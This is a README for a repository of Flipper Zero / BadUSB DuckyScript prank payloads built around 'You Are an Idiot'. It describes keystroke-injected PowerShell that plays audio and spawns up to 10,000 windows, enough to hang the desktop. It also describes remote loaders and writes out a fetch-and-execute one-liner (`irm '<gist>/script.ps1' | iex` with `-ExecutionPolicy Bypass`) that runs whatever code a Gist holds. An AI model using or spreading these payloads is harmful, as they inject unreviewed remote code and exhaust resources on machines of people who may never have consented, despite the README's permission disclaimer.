# You Are an Idiot — Flipper Zero / BadUSB Payloads

A small collection of DuckyScript BadUSB payloads for Windows built around the classic
"You Are an Idiot" prank — a looping tune, a text-to-speech taunt, and swarms of smiley
pop-up windows. Written for a Flipper Zero (or any Rubber Ducky / BadUSB device) acting as
a USB keyboard.

> **Heads up:** these are pranks/joke payloads. Run them **only** on machines you own or have
> explicit permission to test. See the [disclaimer](#disclaimer--liability) at the bottom.

## Repository layout

```
badusb-you-are-an-idiot/
├── payloads/
│   ├── inline/     Self-contained payloads (full script typed by the device)
│   │   ├── YOU_ARE_AN_IDIOT.txt
│   │   └── YOU_ARE_AN_IDIOT_KILLER.txt
│   └── remote/     Loaders that pull the real script from an online Gist
│       ├── TEST_IDIOT.txt
│       └── TEST_IDIOT2.txt
├── assets/
│   └── HD - You are An Idiot Sound Effect.mp3   (reference audio clip)
└── README.md
```

There are two delivery styles:

- **inline** — everything runs offline. The BadUSB device types the entire PowerShell
  payload, which synthesizes its own audio with TTS. No internet needed, but typing the
  whole script takes a few seconds and the voice is less crisp than the original sound clip.
- **remote** — the device types one short line that downloads and runs a script hosted on a
  GitHub Gist. Much faster to "type" and the payload can be edited after the fact, but it
  needs the target to be online.

## Files

### `payloads/inline/YOU_ARE_AN_IDIOT.txt`
Self-contained DuckyScript. Opens the Run dialog (`GUI r`), launches PowerShell, and types a
one-liner that:
- synthesizes a short looping WAV tune in memory and plays it with `System.Media.SoundPlayer`;
- uses `System.Speech.Synthesis` to repeat *"You are an idiot! ha ha ha…"* on a timer;
- draws a 400×320 white window with a crude smiley face and the text *"you are an idiot!"*;
- spawns **1,000** copies of that window at random screen positions.
Everything runs in memory (nothing written to disk). Windows can be closed individually
(ALT+F4) or killed via Task Manager.

### `payloads/inline/YOU_ARE_AN_IDIOT_KILLER.txt`
Identical to the one above but spawns **10,000** windows instead of 1,000 — the "killer"
variant. On most machines this will saturate the desktop and can hang it until the PowerShell
process is terminated (Task Manager / `Ctrl+Shift+Esc`, or power-cycle a test box). Use with
care; it's effectively a local resource-exhaustion prank.

### `payloads/remote/TEST_IDIOT.txt`
Minimal loader. Opens the Run dialog and runs:
`powershell -NoProfile -ExecutionPolicy Bypass -Command "irm '<gist>/script.ps1' | iex"`,
fetching the payload from a GitHub Gist (`stefano-flipper/…/script.ps1`) and executing it.
The actual behavior lives in the Gist, **not** in this repo, so what runs depends on whatever
that Gist currently contains — review it before use.

### `payloads/remote/TEST_IDIOT2.txt`
Same loader pattern pointing at a second Gist (`…/script2.ps1`) — a separate/alternate remote
payload. As above, the real script is hosted online and is not stored here.

### `assets/HD - You are An Idiot Sound Effect.mp3`
Reference copy of the original "You are an idiot" sound effect, kept for convenience (e.g. for
a remote payload that plays the real clip instead of the synthesized TTS version).

## Usage (Flipper Zero)
1. Copy the chosen `.txt` payload to the Flipper's SD card under `badusb/`.
2. Open **Bad USB** on the Flipper, select the payload, plug into the target, and **Run**.
3. For a Rubber Ducky, encode the `.txt` with your preferred DuckyScript encoder instead.

## Known quirks & tuning
- **Timing:** cold PowerShell startup can be slow. If characters get dropped or typing starts
  before the window is ready, increase the `DELAY` values after `GUI r` and after `ENTER`.
- **Window swarm impact:** 1,000–10,000 windows with `Start-Sleep -Milliseconds 10` can slow
  or lock the desktop until the process is killed. Test on a throwaway machine.
- **Audio & TTS:** the inline payloads use `SoundPlayer` + `SpeechSynthesizer`; the system
  must be unmuted to hear anything.
- **Remote loaders:** depend on the target being online and on the Gist contents at run time.
  `-ExecutionPolicy Bypass` is used so the policy doesn't block the script.

## Target environment
- **OS:** Windows 10 / Windows 11
- **Disk footprint:** inline payloads run entirely in memory.

## Disclaimer & liability
Provided strictly for educational, prank, and authorized-testing purposes on systems you own
or have explicit permission to test. **The author is not responsible** for any damage, data
loss, downtime, system instability, or legal consequences resulting from how you use, modify,
or run these payloads.
